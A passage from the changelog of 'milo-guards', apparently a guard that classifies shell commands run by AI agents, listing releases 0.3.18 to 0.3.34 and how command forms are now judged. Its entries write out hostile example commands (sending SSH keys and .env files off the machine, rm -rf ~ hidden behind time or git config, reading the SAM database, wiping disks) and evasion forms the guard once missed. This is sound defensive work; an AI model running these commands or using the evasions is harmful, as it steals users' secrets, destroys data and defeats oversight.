  $env:FOO\System32\config\SAM` are `read_secret`, "reads the Windows
  account database" (a path of one name of three, `$x\config\SAM`, is not it).
  `Start-Job -FilePath $HOME\x.ps1` and `Start-ThreadJob -FilePath` are
  `unknown`, "runs a script outside the workspace", as `Invoke-Command
  -FilePath` is, and `Invoke-Expression C:\Users\me\x` (a string that is one
  path) the same; so is `Import-Module C:\x.psm1` (`ipmo` too, now
  `Import-Module`), "loads a module from outside the workspace", where a module
  by its name (`Import-Module Az`) and a path in the workspace stay safe.
  `sdelete -s C:\Users\me\x` is `delete`, as `Remove-Item -Recurse` is, and
  `sdelete -z C:`, `sdelete -c C:` and `cipher /w:C:\` are `wipe_disk`, "wipes
  the free space of a disk". `sc.exe create x binPath= C:\x.exe` is
  `system_settings`, "changes a system service", as `sc create` is in cmd
  (`sc` in PowerShell is still `Set-Content`), and `New-Service` is
  `system_settings`, "creates a system service"; `sc.exe query` and
  `Get-Service` are as they were. A POSIX shell reading `cat $x/etc/shadow`
  does not read it yet. No everyday answer moves.
- `milo-guards-shell`: a PowerShell bare word that is a variable and a path
  (`$HOME/notes.txt`, `$env:USERPROFILE\notes.txt`, `${HOME}\Documents`),
  which PowerShell makes an expandable string of and the grammar fails on, no
  longer gets the `unreadable` finding `cannot be read in full` when the
  guard reads the line again with such words in double quotes and that
  reading is whole, every word it quoted being an argument of a command
  ([#449](https://github.com/camiloazula/milo-guards/issues/449)). `Get-Content
  $HOME/notes.txt`, `Get-Content $env:USERPROFILE\notes.txt`, `ls
  $HOME\Documents`, `Set-Location $HOME\Documents` and `Copy-Item
  $HOME\a.txt .\b.txt` were `unreadable` and are `safe`, as they are quoted;
  `Remove-Item $env:TEMP\x.txt` is `safe` as the quoted word is. What the
  second reading finds is as before (`Get-Content $HOME\.ssh\id_rsa` is
  `read_secret`, `Remove-Item -Recurse $HOME\Documents` `delete`, `Set-Content
  $HOME\.bashrc x` `overwrite`), without the `unreadable` beside it. A word
  that stays unread keeps the finding: a member access or an index after the
  variable (`$a[0]\x`), a word that starts a command (`$HOME/x arg`), a word
  in an expression, a subexpression or an array (`$x = $HOME/foo`,
  `Get-Content ($HOME/a)`, `echo @($HOME/a)`), a `$` after a character a
  backtick escapes (``cmd /c echo` $HOME\x`&rd` /s` /q` C:\`` is one argument,
  not quoted), and a line with another error in it. `effect` follows: `Get-Content $HOME\x` was `Unknown` and is a read
  (`reads_beyond`, or `reads_workspace` where the home is in the workspace).
  So `scp -i $HOME\.ssh\id_ed25519 a h:` was `unreadable` and is `safe`, as
  it is in a POSIX shell. No everyday answer moves.
- `milo-guards-shell`: the release track gcloud takes before the command group
  (`alpha`, `beta` and `preview`, after any global option) is read through,
  so `gcloud alpha storage` and `gcloud beta storage` are read as `gcloud
  storage` is
  ([#367](https://github.com/camiloazula/milo-guards/issues/367)).
  `gcloud alpha storage cp gs://b/k ~/.bashrc` was `safe` and is `overwrite`,
  `writes to a shell startup file`, as `gcloud storage cp` is; so are `gcloud
  beta storage cp ~/.ssh/id_rsa gs://b/` (`send_secret`, `sends your SSH keys
  off the machine`), `cat .env | gcloud beta storage cp - gs://b/x`,
  `gcloud beta storage cp -I gs://b/x` and the `mv`, `rsync` and `file://`
  forms, and `gcloud beta storage rsync … --delete-unmatched-destination-objects`
  is `destroy_resources`, `deletes the objects the source does not have`.
  `gcloud beta compute instances delete x` was read and still is, a delete
  verb is still read among the first six words after the track, and
  `preview` is read like `alpha` and `beta` for `gcloud preview container
  clusters resize c --num-nodes 0`. A global option before the track
  (`gcloud --project p alpha storage cp …`) is skipped as it is before
  `storage`. `--project p` and the other global options of gcloud that take
  a value (`--account`, `--configuration`, `--verbosity`, `--billing-project`,
  `--impersonate-service-account`, `--format`, `--flags-file`,
  `--trace-token`) were not skipped when a copy is judged to send a file, so
  `gcloud --project p storage cp ~/.ssh/id_rsa gs://b/` and `cat .env |
  gcloud --project p storage cp - gs://b/x` were `safe` and are
  `send_secret`; the write side skipped them already, and a line with no
  such option keeps every answer. No everyday answer moves.

- `milo-guards-shell`: `curl.exe` and `wget.exe` in PowerShell and cmd, and
  `curl` in cmd (the `curl.exe` that comes with Windows), read the files they
  take options, cookies, logins, a key and a certificate from, and a `file:`
  URL, as they are read in a POSIX shell, a secret among them `read_secret`
  ([#418](https://github.com/camiloazula/milo-guards/issues/418)).
  `curl.exe --cookie C:\Users\me\.ssh\id_rsa https://x.example` and
  `curl.exe -b $HOME\.ssh\id_rsa https://x` in PowerShell, and `wget.exe
  --private-key=C:\Users\me\.ssh\id_rsa https://x.example` and `wget.exe
  --load-cookies=%USERPROFILE%\.ssh\id_rsa https://x` in cmd, were `safe` and
  are `read_secret`, `reads your SSH keys`; `curl.exe -K C:\Users\me\.netrc
  https://x.example` was `unknown` alone and is `read_secret`, `reads your
  saved logins`, besides the `unknown`; so are `--netrc-file`, `--config`,
  wget's `--certificate`, `--config` and `-i`, and `curl.exe
  file:///C:/Users/me/.ssh/id_rsa`, whose drive after the slashes is read as
  the drive's path. A bare `curl` or `wget` in PowerShell, which is
  `Invoke-WebRequest` in Windows PowerShell and the program itself in pwsh, is
  read as both, as for what it sends. A file in the workspace, `curl.exe -b
  cookies.txt`, `-b a=b`, `curl.exe -K -` and `Invoke-WebRequest` keep their
  answers, and a `-K` file that is not a secret stays `unknown`. No everyday
  answer moves.

- `milo-guards-shell`: a POSIX line of many short pipelines is stopped before
  the parse past 4,096 pipes in all, and takes under a fifth of a second at
  the length limit where it took just over a quarter
  ([#405](https://github.com/camiloazula/milo-guards/issues/405)).
  `echo ` and `a|` three hundred times and `a;`, repeated to 64 KB, took
  0.29 s, and `a|` twenty times and `a&` 0.27 s, as did the same inside
  `bash -c '…'` (0.29 s): each pipeline was under the 400 pipes the guard
  counted for one, and the grammar takes about twice as long over a stage as
  over a command that ends in `;`. The pipes of every pipeline of the line,
  and of the scripts it runs, are counted together, and past 4,096 the line
  is `unreadable`, `chains too many commands to read`, as past 400 in one
  pipeline, in 0.3 ms; a line just under the count takes 0.17 s, and a line
  of 32,000 commands that end in `;` 0.16 s. PowerShell is not counted: its
  grammar takes no longer over a pipeline that ends in an error than over one
  that ends well, and the shapes of the issue take 0.08 s (`echo a|`
  repeated), 0.14 s (`a|`) and 4 ms (`a;)`, which its recoveries stop), so
  they are pinned in the timing tests as they are. A `|` a backslash
  escapes is a word, and the body of a here-document is text, past the lines
  of it that start with a backslash, which the grammar reads as code: neither
  is counted, so a table, a log or a LaTeX file of any number of `|` written
  through `cat > f <<'EOF'` is read as it was. A body of thousands of lines
  that all start with a backslash (`\a|b|c`), which took 2 to 5 s at 64 KB, is
  counted and stopped. No everyday answer moves.

- `milo-guards-shell`: a copy from a bucket given many options the guard does
  not know is read in linear time, and a line of many different words is not
  read word by word past a bound
  ([#373](https://github.com/camiloazula/milo-guards/issues/373)).
  `aws s3 cp --zz x --zz x … x y` (also `aws s3 sync`, `gsutil cp`, `gcloud
  storage cp`, `azcopy cp`, `rclone copy`) to the length limit took 700 ms at
  64 KB, 11 times as long as at 16 KB (64 ms, where a linear read is about 4
  times): an option the guard does not know the arity of may have taken the
  word after it, so each word that is not a bucket's may be where the copy
  lands, and the names of the files, which are made distinct for a
  destination, were made distinct again for each of thousands. They are made
  distinct once, and the line takes 109 ms, 3.9 times. A line of different
  words (`--zz a0 --zz a1 …`), each read as the destination with the name of
  each, took 9.5 s at 14 KB, with the square of the words: past 64
  different words, the bound `Copy-Item` has, it is `unreadable`, `names too
  many paths to read`, and takes 38 ms at 58 KB. The same word again and again
  is one, and a line with up to 64 different words keeps every answer. No
  everyday answer moves.

- `milo-guards-shell`: a PEP 263 coding declaration in the code given to
  `python -c` (`# coding: utf-7`, `# -*- coding: latin-1 -*-`, `# vim: set
  fileencoding=utf-16 :`) is a comment, as it is to Python, which compiles
  that string as text and ignores the line, so the code is read as it is
  written under every name and wrapper that runs it (`python`, `py`,
  `python3.12`, `uv run python`, a `-c` inside `bash -c`): the line followed
  by `print(1)` is `safe` and by `shutil.rmtree("/home/me")` is `delete`,
  `deletes your home directory`, as they were; the guard did not change.
  The line is pinned by cases, and what Python does read as bytes (a
  here-document, here-string or `-` input, and the bytes literal of `exec`,
  `eval` and `compile`) keeps its answer: a declaration of an encoding
  other than UTF-8 is `unknown`, `runs code the guard does not read`. Code
  written as an ANSI-C word (`python3 -c $'…'`) is only known when it runs,
  with a coding line or without, and is `unknown` as before
  ([#347](https://github.com/camiloazula/milo-guards/issues/347)). No
  everyday answer moves.

## 0.3.34 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: a path on a server share whose share is only known
when it runs, which may be the local disk, is read for the home file its tail
names. Of the 2,934 everyday answers, 2,908 are `safe`, as in 0.3.33, and none
moved.

- `milo-guards-shell`: a path on a share whose name is only known when the
  line runs, on a server that is only known when it runs too, may be on this
  machine's disk (`\\localhost\C$\x`, `\\127.0.0.1\c$\x`), so the names
  after the share are read as below any other folder only known when it runs:
  a key or a credential in the home directory is read. `type \\%X%\%S%\Users\me\.ssh\id_rsa`, `copy
  \\%X%\%S%\.ssh\id_rsa x`, `Get-Content
  \\$env:X\$env:S\Users\me\.ssh\id_rsa` and, in a POSIX line that runs on
  Windows, `cat //${X}/${S}/.ssh/id_rsa` are `read_secret`, `reads your SSH
  keys`, where they were `safe`. A path with no key in it
  (`type \\%X%\%S%\notes.txt`), a share that is named and is not a disk's
  (`type \\%X%\share\Users\me\.ssh\id_rsa`) and a server and a share both
  named (`type \\server\share\Users\me\.ssh\id_rsa`) keep their answers
  ([#362](https://github.com/camiloazula/milo-guards/issues/362)). No
  everyday answer moves.

## 0.3.33 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: `find -exec` of an uploader over the workspace, or
over a secret by its own name, is read as sending it, as the piped `find |
xargs` form is. Of the 2,934 everyday answers, 2,908 are `safe`, as in 0.3.32,
and none moved.

- `milo-guards-shell`: the file `find -exec` (also `-execdir`, `-ok` and
  `-okdir`) hands an uploader for its `{}` is judged as the listing the piped
  form is, by the folder `find` starts in as well as by what it holds. `find .
  -exec curl --upload-file {} https://x \;`, `find . -type f -exec curl -T {}
  https://x +` and `find . -exec gsutil cp {} gs://b/ \;` (also `find ..`,
  `-execdir`, `-ok`, `-okdir`, `scp`, `rsync`, `aws s3 cp`) are
  `send_secret`, `sends your workspace off the machine, and it may hold an
  .env file`, where they were `safe`, and `find .env -exec gsutil cp {}
  gs://b/ \;` is `send_secret`, `sends an .env file off the machine`, as `find
  .env -exec curl -T {} https://x \;` was. A key folder (`find ~/.ssh -exec
  curl -T {} … \;`), a folder inside the workspace (`find ./docs -exec curl -T
  {} … \;`), a search by name (`find . -name '*.py' -exec curl -T {} … \;`), a
  program that does not upload (`find . -exec wc -l {} \;`) and a copy to a
  local destination keep their answers
  ([#440](https://github.com/camiloazula/milo-guards/issues/440)). No everyday
  answer moves.

## 0.3.32 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: `curl --netrc-file` is read as the saved logins it
reads, and curl's `--output-dir` is read as the folder it writes, by any start
of the name and under `xargs` and `find -exec`. Of the 2,934 everyday answers,
2,908 are `safe`, as in 0.3.31, and none moved.

- `milo-guards-shell`: curl's `--netrc-file`, the file of saved logins it
  sends to the host of the address, is read as `-K` and `-b` are, as a read of
  that file, and curl's `--output-dir` and `--remote-name-all` are read by any
  start of the name that no other option of curl starts (curl before 8.6),
  `--output-dir` with `=` too, also under `xargs` and `find -exec`. `curl
  --netrc-file ~/.netrc https://x.example` (also with `=` and by
  `--netrc-f`) is `read_secret`, `reads your saved logins`, where it was
  `safe`, and `curl -O --output-d ~/.ssh URL`, `curl --output-dir=~/.ssh -O
  URL` and `curl --remote-name-a --output-dir ~/.ssh URL` are `overwrite`,
  `writes to your SSH keys`, where they were `safe`. A netrc file in the
  workspace, `curl -n` and `--netrc`, `--key` and `--cert`, a start of the
  names of more than one option (curl's `--out` and `--net`, wget's `--dir`)
  and a folder in the workspace stay `safe`
  ([#378](https://github.com/camiloazula/milo-guards/issues/378)). No everyday
  answer moves.

## 0.3.31 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: a listing fed to an uploader is read as sending the
secrets it lists when it lists the workspace (and its `.env`) or a secret by
its own name, and `gcloud storage cp -` is read as an upload of its input. Of
the 2,934 everyday answers, 2,908 are `safe`, as in 0.3.30, and none moved.

- `milo-guards-shell`: a listing handed to a program that uploads what it
  names is judged by the folder it starts in, not only by what it holds, and
  `gcloud storage cp -` reads its input as `gsutil cp -` does. `find . |
  gsutil cp -I gs://b/`, `find . -type f | xargs -I{} curl -T {} https://x`
  (and `find ..`, `ls -a`, `ls -A`) are `send_secret`, `sends your workspace
  off the machine, and it may hold an .env file`, as `rclone copy . remote:`
  is; `find .env | gsutil cp -I gs://b/` and `ls .env | xargs curl -T` are
  `send_secret`, `sends an .env file off the machine`, and `cat .env |
  gcloud storage cp - gs://b/x` (also `mv`) is `send_secret`, as `cat .env |
  gsutil cp - gs://b/x` is. A folder inside the workspace (`find ./docs |
  gsutil cp -I gs://b/`), a search by name (`find . -name '*.py' |
  gsutil cp -I gs://b/`), `ls` without `-a`, a stage that does not upload
  (`find . | xargs wc -l`) and a copy to a local destination stay `safe`
  ([#437](https://github.com/camiloazula/milo-guards/issues/437)). No
  everyday answer moves.

## 0.3.30 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: `gsutil cp -I` and `gcloud storage cp -I`, which
upload the files their input names, and `gh gist edit`'s added and replacing
files are read as uploads. Of the 2,934 everyday answers, 2,908 are `safe`,
as in 0.3.29, and none moved.

- `milo-guards-shell`: the files `gsutil cp -I` and `gcloud storage cp -I`
  read from their input, and the file `gh gist edit` adds to a gist, are
  judged as the uploads they are. `gsutil cp -I gs://b/x` and `gcloud storage
  cp -I gs://b/x` (`mv`, `--read-paths-from-stdin`) are `unknown`, `uploads
  the files its input names`, as their files are only known when the line
  runs, and `find ~/.ssh | gsutil cp -I gs://b/` and `find ~ | gsutil cp -I
  gs://b/` are `send_secret`, `sends your SSH keys off the machine` and
  `sends your home directory off the machine`, as the files the stage before
  lists are what is uploaded; `gsutil cp -I ./out`, a download, and a listing
  of files that are no secret stay `safe`. `gh gist edit 1 -a ~/.ssh/id_rsa`
  (`--add FILE`, `--add=FILE`, and the local file of `gh gist edit 1 -f x.md
  FILE`) is `send_secret`, as `gh gist create FILE` is, where `gh gist edit 1
  -a ./notes.md` and `gh gist edit 1 --desc x` stay `safe`
  ([#353](https://github.com/camiloazula/milo-guards/issues/353)). No everyday
  answer moves.

## 0.3.29 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: four readings a review of #412 found: `git clone`'s
`--config` by a start of its name, Windows `sort /o`, an option name with a
PowerShell escape or a cmd quote inside it, and a single-quoted `$env:X` in
PowerShell. Of the 2,934 everyday answers, 2,908 are `safe`, as in 0.3.28, and
none moved.

- `milo-guards-shell`: four options written in a form the guard did not read
  are read: `git clone --con=core.sshCommand=x url` (any start of `--config`
  that git takes, `--conf` too) is `unknown`, `runs a command through git
  config`, as `--config=` is, `git clone --checkout url` stays safe;
  `sort /o C:\Windows\win.ini x.txt` in cmd, and `sort.exe` in PowerShell
  (`/O` and `/OUTPUT` too), is `overwrite`, `writes to a system folder`, where
  a bare `sort` in PowerShell, which is `Sort-Object`, and `sort /r x.txt`
  stay safe; PowerShell ``git archive "--out`put=$env:X" HEAD`` and cmd `git
  archive "--out"put=%X% HEAD`, whose option the program reads as
  `--output=…`, are `overwrite`, `writes to a file only known when it runs`,
  as `"--output=$env:X"` is; and PowerShell `git archive '--output=$env:X'
  HEAD`, where the single quotes make `$env:X` the name of a file in the
  folder the line is in and not a drive, is safe, not `writes to a file
  outside the workspace`, while a drive of another name (`ab:X`) and a
  disk's (`C:\x`) are read as before (#415). No everyday answer moves.

## 0.3.28 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: a build's `--build-context NAME=PATH` and a
`--secret` that says `type=file` are judged as the folder and file they hand
the builder. Of the 2,934 everyday answers, 2,908 are `safe`, as in 0.3.27,
and none moved.

- `milo-guards-shell`: a build's second context and a file secret that says
  its type are judged as the folder and the file they send, as the context and
  `--secret id=k,src=PATH` are: `docker buildx build --build-context
  keys=~/.ssh .` is `unreadable`, `builds an image from your SSH keys`, as
  `docker build ~/.ssh` is, also `--build-context=NAME=PATH`, a context of `/`
  or of a path only known when it runs, repeated and in `docker build`,
  `podman build`, `buildah build` and `nerdctl build`, and `docker build
  --secret id=k,type=file,src=~/.ssh/id_rsa` (`source=` too) is `unreadable`,
  `runs a command in a container that mounts your SSH keys`. A context that is
  a URL, `docker-image://` or `oci-layout://`, one in the workspace, a secret of
  the workspace and `type=env` stay `safe`
  ([#422](https://github.com/camiloazula/milo-guards/issues/422)). No everyday
  answer moves.

## 0.3.27 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: the `aws` options that upload a file given as a
plain path (`s3api put-object --body`, `upload-part --body`, the Glacier
uploads) are read as the files they send. Of the 2,934 everyday answers,
2,908 are `safe`, as in 0.3.26, and none moved.

- `milo-guards-shell`: an option of the `aws` command line that takes the
  plain path of a file it uploads is judged as a file sent to the service,
  as a value written `file://PATH` is: `aws s3api put-object --bucket b
  --key k --body ~/.ssh/id_rsa` and `--body .env` are `send_secret`, `sends
  your SSH keys off the machine` and `sends an .env file off the machine`,
  as `aws s3 cp` of the same file is, also `s3api upload-part --body`,
  `glacier upload-archive --body` and `upload-multipart-part --body`,
  `cloudsearchdomain upload-documents --documents` and `mediastore-data
  put-object --body`, with the value after `=` or in the next word and global
  options before the operation. `--body ./out.bin` in the workspace, a value
  only known when it runs, the same option of another operation and a blob the
  CLI reads only as `fileb://` (`lambda update-function-code --zip-file`) stay
  `safe`
  ([#420](https://github.com/camiloazula/milo-guards/issues/420)). No everyday
  answer moves.

## 0.3.26 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: the git config a line gives through
`GIT_CONFIG_PARAMETERS`, `GIT_CONFIG_COUNT`, `GIT_CONFIG_KEY_<n>` and
`GIT_CONFIG_VALUE_<n>` is read as every value each may hold, not the last.
Of the 2,934 everyday answers, 2,908 are `safe`, as in 0.3.25, and none
moved.

- `milo-guards-shell`: the git config a line gives through the environment
  (`GIT_CONFIG_PARAMETERS`, `GIT_CONFIG_COUNT` with `GIT_CONFIG_KEY_<n>` and
  `GIT_CONFIG_VALUE_<n>`) is read as every value the line may have given
  each variable, back to the newest it surely gives, as `GIT_SSH_COMMAND`
  and `GIT_TEMPLATE_DIR` are ([#431](https://github.com/camiloazula/milo-guards/issues/431)).
  A value set in a branch, a subshell, after `||` or as a command's own no
  longer hides the one before it, so `export GIT_CONFIG_COUNT=1
  GIT_CONFIG_KEY_0=core.pager GIT_CONFIG_VALUE_0="rm -rf ~"; if c; then
  GIT_CONFIG_COUNT=0; fi; git log` is `unknown`, "runs a command through
  git config", and `export GIT_CONFIG_COUNT=1
  GIT_CONFIG_KEY_0=init.templateDir GIT_CONFIG_VALUE_0=/tmp/t; if c; then
  GIT_CONFIG_VALUE_0=; fi; git clone url` is `unknown`, "runs a command
  through a template's hooks", where both were `safe`. A value the line
  surely gives (`GIT_CONFIG_COUNT=0;` after the count) still hides the
  ones before it. More than 64 values of a variable, or more than 64 pairs
  of keys and values, are config only known when it runs. No everyday
  answer moves.

## 0.3.25 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: a `git clone` or `git init` that copies a template
from outside the workspace, whose hooks git runs, is `unknown`. Of the 2,934
everyday answers, 2,908 are `safe`, as in 0.3.24, and none moved.

- `milo-guards-shell`: `git clone` and `git init` given a template folder
  outside the workspace, or one only known when it runs, are `unknown`
  ([#414](https://github.com/camiloazula/milo-guards/issues/414)). git
  copies the template's `hooks` into the new repository and runs
  `post-checkout` at the end of a clone, and the hooks of an init at a later
  commit, so `git clone --template=/tmp/t url` (also `--template /tmp/t`, the
  `--templ=` prefix, `--template=$X`), `GIT_TEMPLATE_DIR=/tmp/t git clone
  url` and `git -c init.templateDir=/tmp/t clone url` are `unknown`, "runs a
  command through a template's hooks", and the same for `git init`,
  "installs a template's hooks". A folder in the workspace
  (`--template=./tpl`) is its own, an empty one (`--template=`) is no
  template and wins over the variable and the config, and clone's own `-c
  init.templateDir=…` is set after the copy, so it is no template. No
  everyday answer moves.

## 0.3.24 (2026-12-04)

A patch release. No answer changes: a line of many assignments of a counter
(`D=/x/$RANDOM; …`) and a line of many appends to a variable a program reads
are read in linear time. Of the 2,934 everyday answers, 2,908 are `safe`, as
in 0.3.23, and none moved.

A line of many assignments is read in linear time. What the shell guard
answers does not change: every answer is the one it gave, and none of the
everyday answers moved.

- `milo-guards-shell`: a line of assignments is no longer read in time that
  grows with the square of its length
  ([#388](https://github.com/camiloazula/milo-guards/issues/388)).
  `D=/x/$RANDOM; ` or `ZIPOPT=-q$RANDOM; ` repeated to the length limit took 11 times as long
  at 64 KB as at 16 KB (300 ms against 27 ms, where a linear read is about
  4 times) because the guard searched the whole line for `RANDOM` at each
  assignment to know it names the counter only to read it; it does so once, and
  the line takes 41 ms, 3.9 times. A line that gave variables a program reads
  a value before each command (`if c; then GIT_SSH_COMMAND+=b; fi; ls; ` and
  `PAGER=a0; ls; PAGER=a1; ls; …`) took 7.1 and 4.4 times as long, because each
  command looked through every value the line noted for a library to load
  (`LD_PRELOAD`); it follows the values of those variables only, and they
  take 4.0 and 3.7 times. The timing test of appends to a variable a program reads,
  which failed now and then on CI at 6 to 8 times (12.7 and 14.8 on loaded
  runners) against its limit of 10, takes 3.6 to 3.9 times.

## 0.3.23 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: in csh and tcsh, `set` of a variable tied to the
environment (`home`, `path`, `term`, `user`) is read as the `setenv` it also
is. Of the 2,934 everyday answers, 2,908 are `safe`, as in 0.3.22, and none
moved.

- `milo-guards-shell`: in csh and tcsh, a `set` of `home`, `path`, `term` or
  `user`, which the shell ties to the environment variable of the same name,
  is read as the `setenv` of that variable, whether it is spelled `set
  home=/tmp/evil` or `set home = /tmp/evil`, or sets several in one `set`: `tcsh
  -c 'set home=/tmp/evil; wget https://x.example'` is `unknown`, `takes
  options from a file the guard does not read`, as `setenv HOME /tmp/evil`
  and `HOME=/tmp/evil wget …` are, where it was `safe`. A `set` of any other
  name, a `set` in bash, and a `set` of `home` to the home folder stay `safe`
  ([#357](https://github.com/camiloazula/milo-guards/issues/357)). No everyday
  answer moves.

## 0.3.22 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: JRuby and TruffleRuby named with a version, and
`python3-intel64` and `pypy-c`, are read as the interpreters they are. Of the
2,934 everyday answers, 2,908 are `safe`, as in 0.3.21, and none moved.

- `milo-guards-shell`: a JRuby or TruffleRuby of a version (`jruby9.4`,
  `jruby-9.4`, `truffleruby24`, `truffleruby-24.0`) is read as `jruby` and
  `truffleruby` are, as a `ruby` of a version is: the code it is given inline
  is read, a library it loads from outside the workspace is `unknown`, and its
  `-X` is its own option and not a folder to move to. `jruby-9.4
  -r/etc/x x.rb` is `unknown`, `loads Ruby code from outside the workspace`,
  and `jruby-9.4 -e 'File.delete("/home/me/x")'` is `delete`, `deletes a path
  outside the workspace`, where both were `safe`; `jruby-9.4 --version` and a
  name that only starts like one (`jruby-launcher`) stay `safe`
  ([#358](https://github.com/camiloazula/milo-guards/issues/358)). No everyday
  answer moves.
- `milo-guards-shell`: the Intel-only programs of macOS's universal2 Python
  (`python3-intel64`, `python3.12-intel64`) and PyPy's old program `pypy-c` are
  read as Python, as `python3` and `pypy` are: `python3-intel64 -c "import
  shutil; shutil.rmtree('/home/me')"` and `pypy-c -c …` are `delete`, `deletes
  your home directory`, where they were `safe`, and a script they run outside
  the workspace is `unknown`. `python3-intel64 -c 'print(1)'` stays `safe`, and
  so do names that only start like a Python (`pythonista`, `python3-arm64`)
  ([#376](https://github.com/camiloazula/milo-guards/issues/376)). No everyday
  answer moves.

## 0.3.21 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: where `time` is the program and not the shell's
word (a path, a quoted or escaped `time`, dash and ash, and a `sh` read both
ways), the word after it is the program it runs, even when it looks like an
assignment. Of the 2,934 everyday answers, 2,908 are `safe`, as in 0.3.20,
and none moved.

- `milo-guards-shell`: `time` is read as the shell's word, which steps over an
  assignment after it, only where the shell has one and the line writes it
  bare (a line, `bash -c`, `zsh -c`, `ksh -c`); where the program `time` runs,
  its first word after its options is the program to run, whatever it looks
  like. That is a path (`/usr/bin/time`), another case (`TIME`), a word that
  is quoted or escaped (`'time'`, `\time`), a `time` after another program
  `time` (`/usr/bin/time time X=…`), and the script of dash or ash (`dash -c`,
  `ash -c`, `busybox ash -c`). What is handed to a `sh`, which is dash on
  Debian and Ubuntu and bash on macOS, Fedora, Arch and openSUSE, is read both
  ways, and the line takes the findings of each: `sh -c`, `posh -c`, `watch`,
  and the programs that run a line through `sh -c` (`git submodule foreach`,
  `git rebase -x`, `npx -c`, `npm exec -c`). So `dash -c 'time X=/../bin/rm
  -rf ~'`, `sh -c 'time X=/../bin/rm -rf ~'`, `/usr/bin/time X=/../bin/rm -rf
  ~`, `\time X=/../bin/rm -rf ~`, `watch 'time X=/../bin/rm -rf ~'` and `git
  submodule foreach 'time X=/../bin/rm -rf ~'` are `delete`, `deletes your home
  directory`, where they were `safe`; a word like `X=1` is `unknown`, `runs a
  program named like a variable assignment`, where the program runs (`sh -c
  'time X=1 make'` is `unknown`, `dash -c 'time X=1 rm -rf ~'` is `unknown`
  and no longer `delete`, as dash runs no `rm`); and `time X=1 make`, `bash -c
  'time X=1 make'` and `/usr/bin/time -v make` stay `safe`
  ([#360](https://github.com/camiloazula/milo-guards/issues/360)). No everyday
  answer moves.

## 0.3.20 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: `dd of=` below a folder only known when it runs is
read as the key or startup file in the home directory it may be, in POSIX,
PowerShell and cmd. Of the 2,934 everyday answers, 2,908 are `safe`, as in
0.3.19, and none moved.

- `milo-guards-shell`: an `of=` of `dd` below a folder only known when it runs
  that names a key or a file a tool runs on its own is read as that file in
  the home directory, which the folder may be, as a read of a key is: `dd
  of=$X/.ssh/authorized_keys` is `overwrite`, `writes to your SSH keys`, and
  `dd of="$X/.bashrc"` is `writes to a shell startup file`, where both were
  `wipe_disk`, `writes over a disk or file only known when it runs`. So are
  PowerShell's `dd of=$X\.ssh\authorized_keys` (also with `$HOME` or
  `$env:USERPROFILE`) and cmd's `dd of=%X%\.bashrc`. Any other name below such
  a folder (`dd of=$X/out`) and the folder alone (`dd of=$X`) stay
  `wipe_disk`, and `dd if=` in PowerShell and cmd is still not read, as the
  other POSIX readers there are not
  ([#370](https://github.com/camiloazula/milo-guards/issues/370)). No everyday
  answer moves.

## 0.3.19 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: a container build is judged for what it sends to
the builder, as a container's mount is: its context folder, the file `-f`
names as its Dockerfile, and `--ssh`. Of the 2,934 everyday answers, 2,908
are `safe`, as in 0.3.18, and none moved.

- `milo-guards-shell`: a build is judged for what it sends to the builder,
  which may be a daemon on another machine, as a container's mount is: the
  context folder, the file `-f` names as the Dockerfile and `--ssh`. `docker
  build ~`, `docker build ~/.ssh`, `docker build /` and a folder outside the
  workspace or one only known when it runs are `unreadable`, and the reason
  names the place: `builds an image from your home directory`, `…from your SSH
  keys`, `…from the root of the disk`, `…from a path outside the workspace`,
  `…from a path only known when it runs`; `docker build -f ~/.ssh/id_rsa .` is
  `builds an image with your SSH keys as its Dockerfile`; and `docker build
  --ssh default .`, also `--ssh=default`, `--ssh="$X"` and `--ssh id=PATH`, is
  `gives a build your SSH keys`. Also for `docker buildx build` (and `buildx
  b`), `docker image build`, `podman build`, `nerdctl build`, `buildah bud`
  and `sudo`, in any option order; `docker build .`, `docker build -t x
  ./app`, `docker build -f ./Dockerfile.dev .`, `--build-arg`, a URL or `-` as
  the context, the folder the line is in written as `"$(pwd)"`, `$(pwd)` or
  `$PWD`, the value of any option the guard knows takes one (`--tag`,
  `--source-date-epoch "$X"`, `--sbom-output ../sbom.json`) and `--secret
  id=k,src=.env` in the workspace stay `safe`. By design, two lines that look
  everyday are `unreadable` now: `docker build -t x -f Dockerfile ..` run from
  the workspace root, whose context is a folder holding the workspace, and
  `docker build "$CONTEXT_DIR"`, a context only known when it runs. `--build-context
  NAME=PATH`, which sends a second folder, and `--secret id=k,type=file,src=PATH`
  are not read
  ([#422](https://github.com/camiloazula/milo-guards/issues/422))
  ([#361](https://github.com/camiloazula/milo-guards/issues/361)). No answer of
  the everyday record moves.

## 0.3.18 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: a value of the AWS command line written
`file://PATH` or `fileb://PATH` is read as the file the CLI sends to the
service, a secret among them `send_secret`, as `aws s3 cp` is. Of the 2,934
everyday answers, 2,908 are `safe`, as in 0.3.17, and none moved.

- `milo-guards-shell`: a value of an `aws` command written `file://PATH` or
  `fileb://PATH` is judged as a file uploaded to the service, since the CLI
  reads the file and sends what it holds as the parameter: `aws lambda invoke
  --function-name f --payload fileb://~/.ssh/id_rsa out`, `aws secretsmanager
  create-secret --secret-string file://~/.ssh/id_rsa`, `aws ssm put-parameter
  --value file://~/.aws/credentials` and `--cli-input-json file://.env` are
  `send_secret`, `sends your SSH keys off the machine`, also with the scheme in
  upper case, `$HOME` or a folder only known when it runs
  (`fileb://$X/.ssh/id_rsa`) and `--payload=fileb://…`; `--payload
  fileb://payload.json` and `--cli-input-json file://cfg.json` in the
  workspace, `--payload '{"a":1}'` and a value that holds `file://` later in
